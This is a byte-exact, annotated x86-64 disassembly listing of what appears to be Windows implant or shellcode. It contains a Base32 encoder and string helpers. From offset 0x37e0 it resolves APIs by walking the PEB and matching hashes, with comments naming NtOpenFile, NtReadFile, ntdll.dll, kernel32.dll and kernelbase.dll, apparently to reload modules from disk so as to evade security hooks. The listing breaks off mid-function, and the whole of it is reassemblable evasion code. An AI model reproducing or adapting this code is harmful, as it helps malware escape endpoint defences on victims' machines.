000031e1: 90                         nop
000031e2: 90                         nop
000031e3: 90                         nop
000031e4: 90                         nop
000031e5: 90                         nop
000031e6: 90                         nop
000031e7: 90                         nop
000031e8: 90                         nop
000031e9: 90                         nop
000031ea: 90                         nop
000031eb: 90                         nop
000031ec: 90                         nop
000031ed: 90                         nop
000031ee: 90                         nop
000031ef: 90                         nop
000031f0: 48 85 c9                   test rcx, rcx
000031f3: 74 33                      je 0x3228
000031f5: 0f be 01                   movsx eax, byte ptr [rcx]
000031f8: 45 31 c0                   xor r8d, r8d
000031fb: 83 e8 30                   sub eax, 0x30
000031fe: 83 f8 09                   cmp eax, 9
00003201: 77 1c                      ja 0x321f
00003203: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003208: 43 8d 14 80                lea edx, [r8 + r8*4]
0000320c: 48 83 c1 01                add rcx, 1
00003210: 44 8d 04 50                lea r8d, [rax + rdx*2]
00003214: 0f be 01                   movsx eax, byte ptr [rcx]
00003217: 83 e8 30                   sub eax, 0x30
0000321a: 83 f8 09                   cmp eax, 9
0000321d: 76 e9                      jbe 0x3208
0000321f: 44 89 c0                   mov eax, r8d
00003222: c3                         ret
00003223: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003228: 45 31 c0                   xor r8d, r8d
0000322b: 44 89 c0                   mov eax, r8d
0000322e: c3                         ret
0000322f: 90                         nop
00003230: 41 54                      push r12
00003232: 49 89 d4                   mov r12, rdx
00003235: 45 31 c9                   xor r9d, r9d
00003238: 31 d2                      xor edx, edx
0000323a: 57                         push rdi
0000323b: 56                         push rsi
0000323c: 4c 89 c6                   mov rsi, r8
0000323f: 41 b8 01 00 00 00          mov r8d, 1
00003245: 53                         push rbx
00003246: 48 89 cb                   mov rbx, rcx
00003249: 4c 89 e1                   mov rcx, r12
0000324c: 48 83 ec 58                sub rsp, 0x58
00003250: 48 c7 44 24 30 00 00 00 00 mov qword ptr [rsp + 0x30], 0
00003259: 48 8d 7c 24 4c             lea rdi, [rsp + 0x4c]
0000325e: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00003267: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
0000326c: ff 93 18 02 00 00          call qword ptr [rbx + 0x218]
00003272: ba 08 00 00 00             mov edx, 8
00003277: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00003280: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00003284: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00003288: 8b 44 24 4c                mov eax, dword ptr [rsp + 0x4c]
0000328c: 44 8d 40 01                lea r8d, [rax + 1]
00003290: ff 93 10 01 00 00          call qword ptr [rbx + 0x110]
00003296: 48 89 06                   mov qword ptr [rsi], rax
00003299: 48 85 c0                   test rax, rax
0000329c: 74 7a                      je 0x3318
0000329e: 4c 89 e1                   mov rcx, r12
000032a1: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
000032a6: 49 89 c1                   mov r9, rax
000032a9: 31 d2                      xor edx, edx
000032ab: 48 c7 44 24 30 00 00 00 00 mov qword ptr [rsp + 0x30], 0
000032b4: 41 b8 01 00 00 00          mov r8d, 1
000032ba: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
000032c3: ff 93 18 02 00 00          call qword ptr [rbx + 0x218]
000032c9: 41 89 c4                   mov r12d, eax
000032cc: 85 c0                      test eax, eax
000032ce: 75 30                      jne 0x3300
000032d0: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000032d9: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000032dd: 4c 8b 06                   mov r8, qword ptr [rsi]
000032e0: 31 d2                      xor edx, edx
000032e2: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000032e6: ff 93 20 01 00 00          call qword ptr [rbx + 0x120]
000032ec: 48 83 c4 58                add rsp, 0x58
000032f0: 44 89 e0                   mov eax, r12d
000032f3: 5b                         pop rbx
000032f4: 5e                         pop rsi
000032f5: 5f                         pop rdi
000032f6: 41 5c                      pop r12
000032f8: c3                         ret
000032f9: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003300: 44 8b 64 24 4c             mov r12d, dword ptr [rsp + 0x4c]
00003305: 48 83 c4 58                add rsp, 0x58
00003309: 5b                         pop rbx
0000330a: 5e                         pop rsi
0000330b: 44 89 e0                   mov eax, r12d
0000330e: 5f                         pop rdi
0000330f: 41 5c                      pop r12
00003311: c3                         ret
00003312: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003318: 48 83 c4 58                add rsp, 0x58
0000331c: 41 bc 7a 00 00 00          mov r12d, 0x7a
00003322: 5b                         pop rbx
00003323: 44 89 e0                   mov eax, r12d
00003326: 5e                         pop rsi
00003327: 5f                         pop rdi
00003328: 41 5c                      pop r12
0000332a: c3                         ret
0000332b: 90                         nop
0000332c: 90                         nop
0000332d: 90                         nop
0000332e: 90                         nop
0000332f: 90                         nop
00003330: 48 b8 41 42 43 44 45 46 47 48 movabs rax, 0x4847464544434241   ; literal "ABCDEFGH"
0000333a: 55                         push rbp
0000333b: 49 89 ca                   mov r10, rcx
0000333e: 48 89 e5                   mov rbp, rsp
00003341: 41 57                      push r15
00003343: 41 56                      push r14
00003345: 49 89 d6                   mov r14, rdx
00003348: 48 ba 49 4a 4b 4c 4d 4e 4f 50 movabs rdx, 0x504f4e4d4c4b4a49   ; literal "IJKLMNOP"
00003352: 41 55                      push r13
00003354: 41 54                      push r12
00003356: 4d 89 cc                   mov r12, r9
00003359: 57                         push rdi
0000335a: 56                         push rsi
0000335b: 49 63 f0                   movsxd rsi, r8d
0000335e: 53                         push rbx
0000335f: 44 8d 04 36                lea r8d, [rsi + rsi]
00003363: 4d 63 c0                   movsxd r8, r8d
00003366: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000336a: 48 83 ec 60                sub rsp, 0x60
0000336e: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00003373: 48 b8 51 52 53 54 55 56 57 58 movabs rax, 0x5857565554535251   ; literal "QRSTUVWX"
0000337d: 48 89 54 24 38             mov qword ptr [rsp + 0x38], rdx
00003382: 48 ba 59 5a 32 33 34 35 36 37 movabs rdx, 0x3736353433325a59   ; literal "YZ234567"
0000338c: 48 89 54 24 48             mov qword ptr [rsp + 0x48], rdx
00003391: ba 08 00 00 00             mov edx, 8
00003396: 48 89 44 24 40             mov qword ptr [rsp + 0x40], rax
0000339b: c6 44 24 50 00             mov byte ptr [rsp + 0x50], 0
000033a0: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000033a9: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000033ad: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000033b1: 41 ff 92 10 01 00 00       call qword ptr [r10 + 0x110]
000033b8: 48 89 74 24 28             mov qword ptr [rsp + 0x28], rsi
000033bd: 49 89 04 24                mov qword ptr [r12], rax
000033c1: 48 85 f6                   test rsi, rsi
000033c4: 0f 84 09 01 00 00          je 0x34d3
000033ca: 31 ff                      xor edi, edi
000033cc: 31 f6                      xor esi, esi
000033ce: 41 bf 03 00 00 00          mov r15d, 3
000033d4: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000033d8: 48 8b 5c 24 28             mov rbx, qword ptr [rsp + 0x28]
000033dd: ba 05 00 00 00             mov edx, 5
000033e2: 89 7c 24 24                mov dword ptr [rsp + 0x24], edi
000033e6: 89 7c 24 20                mov dword ptr [rsp + 0x20], edi
000033ea: 48 29 f3                   sub rbx, rsi
000033ed: 48 83 fb 05                cmp rbx, 5
000033f1: 48 0f 47 da                cmova rbx, rdx
000033f5: 31 d2                      xor edx, edx
000033f7: 44 8d 6b ff                lea r13d, [rbx - 1]
000033fb: eb 2c                      jmp 0x3429
000033fd: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003400: 44 89 d1                   mov ecx, r10d
00003403: 41 d3 f8                   sar r8d, cl
00003406: 44 89 c1                   mov ecx, r8d
00003409: 83 e1 1f                   and ecx, 0x1f
0000340c: 48 01 f8                   add rax, rdi
0000340f: 0f b6 4c 0c 30             movzx ecx, byte ptr [rsp + rcx + 0x30]
00003414: 88 0c 10                   mov byte ptr [rax + rdx], cl
00003417: 48 83 c2 01                add rdx, 1
0000341b: 48 83 fa 08                cmp rdx, 8
0000341f: 0f 84 8f 00 00 00          je 0x34b4
00003425: 49 8b 04 24                mov rax, qword ptr [r12]
00003429: 8d 0c 92                   lea ecx, [rdx + rdx*4]
0000342c: 45 89 fa                   mov r10d, r15d
0000342f: 41 89 d0                   mov r8d, edx
00003432: 41 89 cb                   mov r11d, ecx
00003435: 83 e1 07                   and ecx, 7
00003438: 41 c1 fb 03                sar r11d, 3
0000343c: 41 29 ca                   sub r10d, ecx
0000343f: 44 39 db                   cmp ebx, r11d
00003442: 7e 3c                      jle 0x3480
00003444: 4d 63 cb                   movsxd r9, r11d
00003447: 49 01 f1                   add r9, rsi
0000344a: 47 0f b6 04 0e             movzx r8d, byte ptr [r14 + r9]
0000344f: 45 85 d2                   test r10d, r10d
00003452: 7f ac                      jg 0x3400
00003454: 83 e9 03                   sub ecx, 3
00003457: 41 d3 e0                   shl r8d, cl
0000345a: 44 89 c1                   mov ecx, r8d
0000345d: 45 85 d2                   test r10d, r10d
00003460: 74 a7                      je 0x3409
00003462: 45 39 dd                   cmp r13d, r11d
00003465: 7e a2                      jle 0x3409
00003467: 47 0f b6 4c 0e 01          movzx r9d, byte ptr [r14 + r9 + 1]
0000346d: 41 8d 4a 08                lea ecx, [r10 + 8]
00003471: 41 d3 f9                   sar r9d, cl
00003474: 44 89 c9                   mov ecx, r9d
00003477: 44 09 c1                   or ecx, r8d
0000347a: eb 8d                      jmp 0x3409
0000347c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003480: 8b 4c 24 20                mov ecx, dword ptr [rsp + 0x20]
00003484: 01 d1                      add ecx, edx
00003486: ba 08 00 00 00             mov edx, 8
0000348b: 44 29 c2                   sub edx, r8d
0000348e: 48 63 c9                   movsxd rcx, ecx
00003491: 44 8d 42 ff                lea r8d, [rdx - 1]
00003495: 48 8d 51 01                lea rdx, [rcx + 1]
00003499: 49 01 d0                   add r8, rdx
0000349c: eb 0a                      jmp 0x34a8
0000349e: 66 90                      nop   ; GAS-encoding override (exact bytes)
000034a0: 49 8b 04 24                mov rax, qword ptr [r12]
000034a4: 48 83 c2 01                add rdx, 1
000034a8: c6 04 08 3d                mov byte ptr [rax + rcx], 0x3d
000034ac: 48 89 d1                   mov rcx, rdx
000034af: 49 39 d0                   cmp r8, rdx
000034b2: 75 ec                      jne 0x34a0
000034b4: 8b 44 24 24                mov eax, dword ptr [rsp + 0x24]
000034b8: 48 83 c6 05                add rsi, 5
000034bc: 48 83 c7 08                add rdi, 8
000034c0: 83 c0 08                   add eax, 8
000034c3: 48 39 74 24 28             cmp qword ptr [rsp + 0x28], rsi
000034c8: 76 0b                      jbe 0x34d5
000034ca: 49 8b 04 24                mov rax, qword ptr [r12]
000034ce: e9 05 ff ff ff             jmp 0x33d8
000034d3: 31 c0                      xor eax, eax
000034d5: 48 8d 65 c8                lea rsp, [rbp - 0x38]
000034d9: 5b                         pop rbx
000034da: 5e                         pop rsi
000034db: 5f                         pop rdi
000034dc: 41 5c                      pop r12
000034de: 41 5d                      pop r13
000034e0: 41 5e                      pop r14
000034e2: 41 5f                      pop r15
000034e4: 5d                         pop rbp
000034e5: c3                         ret
000034e6: 90                         nop
000034e7: 90                         nop
000034e8: 90                         nop
000034e9: 90                         nop
000034ea: 90                         nop
000034eb: 90                         nop
000034ec: 90                         nop
000034ed: 90                         nop
000034ee: 90                         nop
000034ef: 90                         nop
000034f0: 41 55                      push r13
000034f2: 45 89 c5                   mov r13d, r8d
000034f5: 41 b8 01 00 00 40          mov r8d, 0x40000001
000034fb: 41 54                      push r12
000034fd: 49 89 d4                   mov r12, rdx
00003500: 44 89 ea                   mov edx, r13d
00003503: 57                         push rdi
00003504: 56                         push rsi
00003505: 4c 89 ce                   mov rsi, r9
00003508: 45 31 c9                   xor r9d, r9d
0000350b: 53                         push rbx
0000350c: 48 89 cb                   mov rbx, rcx
0000350f: 4c 89 e1                   mov rcx, r12
00003512: 48 83 ec 40                sub rsp, 0x40
00003516: 48 8d 7c 24 3c             lea rdi, [rsp + 0x3c]
0000351b: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003520: ff 93 20 02 00 00          call qword ptr [rbx + 0x220]
00003526: ba 08 00 00 00             mov edx, 8
0000352b: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00003534: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00003538: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
0000353c: 8b 44 24 3c                mov eax, dword ptr [rsp + 0x3c]
00003540: 44 8d 40 01                lea r8d, [rax + 1]
00003544: ff 93 10 01 00 00          call qword ptr [rbx + 0x110]
0000354a: 48 89 06                   mov qword ptr [rsi], rax
0000354d: 48 85 c0                   test rax, rax
00003550: 74 66                      je 0x35b8
00003552: 4c 89 e1                   mov rcx, r12
00003555: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
0000355a: 49 89 c1                   mov r9, rax
0000355d: 44 89 ea                   mov edx, r13d
00003560: 41 b8 01 00 00 40          mov r8d, 0x40000001
00003566: ff 93 20 02 00 00          call qword ptr [rbx + 0x220]
0000356c: 41 89 c4                   mov r12d, eax
0000356f: 85 c0                      test eax, eax
00003571: 75 2d                      jne 0x35a0
00003573: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000357c: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00003580: 4c 8b 06                   mov r8, qword ptr [rsi]
00003583: 31 d2                      xor edx, edx
00003585: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00003589: ff 93 20 01 00 00          call qword ptr [rbx + 0x120]
0000358f: 48 83 c4 40                add rsp, 0x40
00003593: 44 89 e0                   mov eax, r12d
00003596: 5b                         pop rbx
00003597: 5e                         pop rsi
00003598: 5f                         pop rdi
00003599: 41 5c                      pop r12
0000359b: 41 5d                      pop r13
0000359d: c3                         ret
0000359e: 66 90                      nop   ; GAS-encoding override (exact bytes)
000035a0: 48 83 c4 40                add rsp, 0x40
000035a4: 41 bc 01 00 00 00          mov r12d, 1
000035aa: 5b                         pop rbx
000035ab: 44 89 e0                   mov eax, r12d
000035ae: 5e                         pop rsi
000035af: 5f                         pop rdi
000035b0: 41 5c                      pop r12
000035b2: 41 5d                      pop r13
000035b4: c3                         ret
000035b5: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000035b8: 48 83 c4 40                add rsp, 0x40
000035bc: 41 bc 7a 00 00 00          mov r12d, 0x7a
000035c2: 5b                         pop rbx
000035c3: 44 89 e0                   mov eax, r12d
000035c6: 5e                         pop rsi
000035c7: 5f                         pop rdi
000035c8: 41 5c                      pop r12
000035ca: 41 5d                      pop r13
000035cc: c3                         ret
000035cd: 90                         nop
000035ce: 90                         nop
000035cf: 90                         nop
000035d0: 48 85 c9                   test rcx, rcx
000035d3: 74 2b                      je 0x3600
000035d5: 48 85 d2                   test rdx, rdx
000035d8: 74 26                      je 0x3600
000035da: 45 31 c9                   xor r9d, r9d
000035dd: 4d 85 c0                   test r8, r8
000035e0: 74 18                      je 0x35fa
000035e2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000035e8: 42 0f b6 04 0a             movzx eax, byte ptr [rdx + r9]
000035ed: 42 88 04 09                mov byte ptr [rcx + r9], al
000035f1: 49 83 c1 01                add r9, 1
000035f5: 4d 39 c8                   cmp r8, r9
000035f8: 75 ee                      jne 0x35e8
000035fa: 48 89 c8                   mov rax, rcx
000035fd: c3                         ret
000035fe: 66 90                      nop   ; GAS-encoding override (exact bytes)
00003600: 31 c0                      xor eax, eax
00003602: c3                         ret
00003603: 90                         nop
00003604: 90                         nop
00003605: 90                         nop
00003606: 90                         nop
00003607: 90                         nop
00003608: 90                         nop
00003609: 90                         nop
0000360a: 90                         nop
0000360b: 90                         nop
0000360c: 90                         nop
0000360d: 90                         nop
0000360e: 90                         nop
0000360f: 90                         nop
00003610: 48 85 c9                   test rcx, rcx
00003613: 74 53                      je 0x3668
00003615: 48 85 d2                   test rdx, rdx
00003618: 74 4e                      je 0x3668
0000361a: 49 89 c8                   mov r8, rcx
0000361d: 48 83 ec 28                sub rsp, 0x28
00003621: 48 89 d1                   mov rcx, rdx
00003624: e8 a7 00 00 00             call 0x36d0
00003629: 4c 89 c1                   mov rcx, r8
0000362c: 49 89 c1                   mov r9, rax
0000362f: e8 9c 00 00 00             call 0x36d0
00003634: 4c 01 c0                   add rax, r8
00003637: 4d 85 c9                   test r9, r9
0000363a: 74 21                      je 0x365d
0000363c: 31 c9                      xor ecx, ecx
0000363e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00003640: 44 0f b6 14 0a             movzx r10d, byte ptr [rdx + rcx]
00003645: 44 88 14 08                mov byte ptr [rax + rcx], r10b
00003649: 48 83 c1 01                add rcx, 1
0000364d: 49 39 c9                   cmp r9, rcx
00003650: 75 ee                      jne 0x3640
00003652: 4c 89 c1                   mov rcx, r8
00003655: e8 76 00 00 00             call 0x36d0
0000365a: 4c 01 c0                   add rax, r8
0000365d: c6 00 00                   mov byte ptr [rax], 0
00003660: 48 83 c4 28                add rsp, 0x28
00003664: c3                         ret
00003665: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003668: c3                         ret
00003669: 90                         nop
0000366a: 90                         nop
0000366b: 90                         nop
0000366c: 90                         nop
0000366d: 90                         nop
0000366e: 90                         nop
0000366f: 90                         nop
00003670: 48 85 c9                   test rcx, rcx
00003673: 74 33                      je 0x36a8
00003675: 48 85 d2                   test rdx, rdx
00003678: 74 2e                      je 0x36a8
0000367a: 31 c0                      xor eax, eax
0000367c: eb 0b                      jmp 0x3689
0000367e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00003680: 48 83 c0 01                add rax, 1
00003684: 45 38 c8                   cmp r8b, r9b
00003687: 75 17                      jne 0x36a0
00003689: 44 0f b6 04 01             movzx r8d, byte ptr [rcx + rax]
0000368e: 44 0f b6 0c 02             movzx r9d, byte ptr [rdx + rax]
00003693: 45 84 c0                   test r8b, r8b
00003696: 75 e8                      jne 0x3680
00003698: 41 0f b6 c1                movzx eax, r9b
0000369c: f7 d8                      neg eax
0000369e: c3                         ret
0000369f: 90                         nop
000036a0: 41 0f b6 c0                movzx eax, r8b
000036a4: 44 29 c8                   sub eax, r9d
000036a7: c3                         ret
000036a8: b8 ff ff ff ff             mov eax, 0xffffffff
000036ad: c3                         ret
000036ae: 90                         nop
000036af: 90                         nop
000036b0: 48 85 c9                   test rcx, rcx
000036b3: 74 0b                      je 0x36c0
000036b5: e9 16 00 00 00             jmp 0x36d0   ; GAS-encoding override (exact bytes)
000036ba: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000036c0: 31 c0                      xor eax, eax
000036c2: c3                         ret
000036c3: 90                         nop
000036c4: 90                         nop
000036c5: 90                         nop
000036c6: 90                         nop
000036c7: 90                         nop
000036c8: 90                         nop
000036c9: 90                         nop
000036ca: 90                         nop
000036cb: 90                         nop
000036cc: 90                         nop
000036cd: 90                         nop
000036ce: 90                         nop
000036cf: 90                         nop
000036d0: 31 c0                      xor eax, eax
000036d2: 80 39 00                   cmp byte ptr [rcx], 0
000036d5: 74 19                      je 0x36f0
000036d7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000036e0: 48 83 c0 01                add rax, 1
000036e4: 80 3c 01 00                cmp byte ptr [rcx + rax], 0
000036e8: 75 f6                      jne 0x36e0
000036ea: c3                         ret
000036eb: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000036f0: c3                         ret
000036f1: 90                         nop
000036f2: 90                         nop
000036f3: 90                         nop
000036f4: 90                         nop
000036f5: 90                         nop
000036f6: 90                         nop
000036f7: 90                         nop
000036f8: 90                         nop
000036f9: 90                         nop
000036fa: 90                         nop
000036fb: 90                         nop
000036fc: 90                         nop
000036fd: 90                         nop
000036fe: 90                         nop
000036ff: 90                         nop
00003700: 48 85 c9                   test rcx, rcx
00003703: 74 4b                      je 0x3750
00003705: 48 85 d2                   test rdx, rdx
00003708: 74 46                      je 0x3750
0000370a: 44 0f b6 0a                movzx r9d, byte ptr [rdx]
0000370e: 48 89 c8                   mov rax, rcx
00003711: 45 84 c9                   test r9b, r9b
00003714: 75 0e                      jne 0x3724
00003716: eb 37                      jmp 0x374f
00003718: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003720: 48 83 c1 01                add rcx, 1
00003724: 0f b6 01                   movzx eax, byte ptr [rcx]
00003727: 84 c0                      test al, al
00003729: 74 25                      je 0x3750
0000372b: 41 38 c1                   cmp r9b, al
0000372e: 75 f0                      jne 0x3720
00003730: 45 89 c8                   mov r8d, r9d
00003733: 31 c0                      xor eax, eax
00003735: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003738: 44 38 04 01                cmp byte ptr [rcx + rax], r8b
0000373c: 75 e2                      jne 0x3720
0000373e: 48 83 c0 01                add rax, 1
00003742: 44 0f b6 04 02             movzx r8d, byte ptr [rdx + rax]
00003747: 45 84 c0                   test r8b, r8b
0000374a: 75 ec                      jne 0x3738
0000374c: 48 89 c8                   mov rax, rcx
0000374f: c3                         ret
00003750: 31 c0                      xor eax, eax
00003752: c3                         ret
00003753: 90                         nop
00003754: 90                         nop
00003755: 90                         nop
00003756: 90                         nop
00003757: 90                         nop
00003758: 90                         nop
00003759: 90                         nop
0000375a: 90                         nop
0000375b: 90                         nop
0000375c: 90                         nop
0000375d: 90                         nop
0000375e: 90                         nop
0000375f: 90                         nop
00003760: 48 85 c9                   test rcx, rcx
00003763: 74 0b                      je 0x3770
00003765: e9 16 00 00 00             jmp 0x3780   ; GAS-encoding override (exact bytes)
0000376a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003770: 31 c0                      xor eax, eax
00003772: c3                         ret
00003773: 90                         nop
00003774: 90                         nop
00003775: 90                         nop
00003776: 90                         nop
00003777: 90                         nop
00003778: 90                         nop
00003779: 90                         nop
0000377a: 90                         nop
0000377b: 90                         nop
0000377c: 90                         nop
0000377d: 90                         nop
0000377e: 90                         nop
0000377f: 90                         nop
00003780: 66 83 39 00                cmp word ptr [rcx], 0
00003784: 74 49                      je 0x37cf
00003786: 31 c0                      xor eax, eax
00003788: eb 29                      jmp 0x37b3
0000378a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003790: 66 83 7c 41 04 00          cmp word ptr [rcx + rax*2 + 4], 0
00003796: 4c 8d 40 02                lea r8, [rax + 2]
0000379a: 74 23                      je 0x37bf
0000379c: 66 83 7c 41 06 00          cmp word ptr [rcx + rax*2 + 6], 0
000037a2: 4c 8d 40 03                lea r8, [rax + 3]
000037a6: 74 17                      je 0x37bf
000037a8: 48 83 c0 04                add rax, 4
000037ac: 66 83 3c 41 00             cmp word ptr [rcx + rax*2], 0
000037b1: 74 15                      je 0x37c8
000037b3: 66 83 7c 41 02 00          cmp word ptr [rcx + rax*2 + 2], 0
000037b9: 4c 8d 40 01                lea r8, [rax + 1]
000037bd: 75 d1                      jne 0x3790
000037bf: 4c 89 c0                   mov rax, r8
000037c2: c3                         ret
000037c3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000037c8: 49 89 c0                   mov r8, rax
000037cb: 4c 89 c0                   mov rax, r8
000037ce: c3                         ret
000037cf: 45 31 c0                   xor r8d, r8d
000037d2: eb eb                      jmp 0x37bf
000037d4: 90                         nop
000037d5: 90                         nop
000037d6: 90                         nop
000037d7: 90                         nop
000037d8: 90                         nop
000037d9: 90                         nop
000037da: 90                         nop
000037db: 90                         nop
000037dc: 90                         nop
000037dd: 90                         nop
000037de: 90                         nop
000037df: 90                         nop
000037e0: 55                         push rbp
000037e1: ba b0 da 18 77             mov edx, 0x7718dab0   ; API hash 0x7718dab0 -> NtOpenFile
000037e6: 48 89 e5                   mov rbp, rsp
000037e9: 53                         push rbx
000037ea: 48 89 cb                   mov rbx, rcx
000037ed: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000037f1: 48 83 ec 40                sub rsp, 0x40
000037f5: 4c 8b 81 d8 00 00 00       mov r8, qword ptr [rcx + 0xd8]
000037fc: e8 0f ce ff ff             call 0x610
00003801: 41 b8 01 00 00 00          mov r8d, 1
00003807: 31 d2                      xor edx, edx
00003809: 48 89 83 48 01 00 00       mov qword ptr [rbx + 0x148], rax
00003810: 48 89 c1                   mov rcx, rax
00003813: e8 b8 d5 ff ff             call 0xdd0
00003818: 48 8b 8b 48 01 00 00       mov rcx, qword ptr [rbx + 0x148]
0000381f: 66 89 83 7c 01 00 00       mov word ptr [rbx + 0x17c], ax
00003826: e8 c5 d2 ff ff             call 0xaf0
0000382b: 4c 8b 83 d8 00 00 00       mov r8, qword ptr [rbx + 0xd8]
00003832: ba cd 57 c5 ed             mov edx, 0xedc557cd   ; API hash 0xedc557cd -> NtReadFile
00003837: 48 89 d9                   mov rcx, rbx
0000383a: 48 89 83 98 01 00 00       mov qword ptr [rbx + 0x198], rax
00003841: e8 ca cd ff ff             call 0x610
00003846: 41 b8 01 00 00 00          mov r8d, 1
0000384c: 31 d2                      xor edx, edx
0000384e: 48 89 83 50 01 00 00       mov qword ptr [rbx + 0x150], rax
00003855: 48 89 c1                   mov rcx, rax
00003858: e8 73 d5 ff ff             call 0xdd0
0000385d: 48 8b 8b 50 01 00 00       mov rcx, qword ptr [rbx + 0x150]
00003864: 66 89 83 7e 01 00 00       mov word ptr [rbx + 0x17e], ax
0000386b: e8 80 d2 ff ff             call 0xaf0
00003870: 41 b8 01 00 00 00          mov r8d, 1
00003876: ba 2f 7e f3 cf             mov edx, 0xcff37e2f   ; module-name hash 0xcff37e2f -> kernelbase.dll
0000387b: 31 c9                      xor ecx, ecx
0000387d: 48 89 83 a0 01 00 00       mov qword ptr [rbx + 0x1a0], rax
00003884: 48 c7 44 24 30 00 00 00 00 mov qword ptr [rsp + 0x30], 0
0000388d: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00003896: e8 35 cf ff ff             call 0x7d0
0000389b: 48 89 c1                   mov rcx, rax
0000389e: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
000038a3: e8 b8 fe ff ff             call 0x3760
000038a8: 4c 8d 4c 24 30             lea r9, [rsp + 0x30]
000038ad: 45 31 c0                   xor r8d, r8d
000038b0: 31 d2                      xor edx, edx
000038b2: 01 c0                      add eax, eax
000038b4: b9 01 00 00 00             mov ecx, 1
000038b9: 66 89 44 24 30             mov word ptr [rsp + 0x30], ax
000038be: 83 c0 02                   add eax, 2
000038c1: 66 89 44 24 32             mov word ptr [rsp + 0x32], ax
000038c6: 48 8d 83 e8 00 00 00       lea rax, [rbx + 0xe8]
000038cd: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
000038d2: ff 93 40 01 00 00          call qword ptr [rbx + 0x140]
000038d8: 41 b8 01 00 00 00          mov r8d, 1
000038de: ba ae 44 c9 56             mov edx, 0x56c944ae   ; module-name hash 0x56c944ae -> ntdll.dll
000038e3: 31 c9                      xor ecx, ecx
000038e5: e8 e6 ce ff ff             call 0x7d0
000038ea: 48 8b 93 d8 00 00 00       mov rdx, qword ptr [rbx + 0xd8]
000038f1: 48 89 d9                   mov rcx, rbx
000038f4: 49 89 c0                   mov r8, rax
000038f7: e8 74 d5 ff ff             call 0xe70
000038fc: 44 0f b7 8b 80 01 00 00    movzx r9d, word ptr [rbx + 0x180]
00003904: 66 45 85 c9                test r9w, r9w
00003908: 75 76                      jne 0x3980
0000390a: 45 31 c0                   xor r8d, r8d
0000390d: 31 d2                      xor edx, edx
0000390f: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00003916: ff 93 58 01 00 00          call qword ptr [rbx + 0x158]
0000391c: 41 b8 01 00 00 00          mov r8d, 1
00003922: ba 5a 3d 6e fe             mov edx, 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
00003927: 31 c9                      xor ecx, ecx
00003929: e8 a2 ce ff ff             call 0x7d0
0000392e: 48 8b 93 e0 00 00 00       mov rdx, qword ptr [rbx + 0xe0]
00003935: 48 89 d9                   mov rcx, rbx
00003938: 49 89 c0                   mov r8, rax
0000393b: e8 30 d5 ff ff             call 0xe70
00003940: 48 8b 93 e8 00 00 00       mov rdx, qword ptr [rbx + 0xe8]
00003947: 4c 8b 44 24 38             mov r8, qword ptr [rsp + 0x38]
0000394c: 48 89 d9                   mov rcx, rbx
0000394f: e8 1c d5 ff ff             call 0xe70
00003954: 44 0f b7 8b 80 01 00 00    movzx r9d, word ptr [rbx + 0x180]
0000395c: 66 45 85 c9                test r9w, r9w
00003960: 75 46                      jne 0x39a8
00003962: 45 31 c0                   xor r8d, r8d
00003965: 31 d2                      xor edx, edx
00003967: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
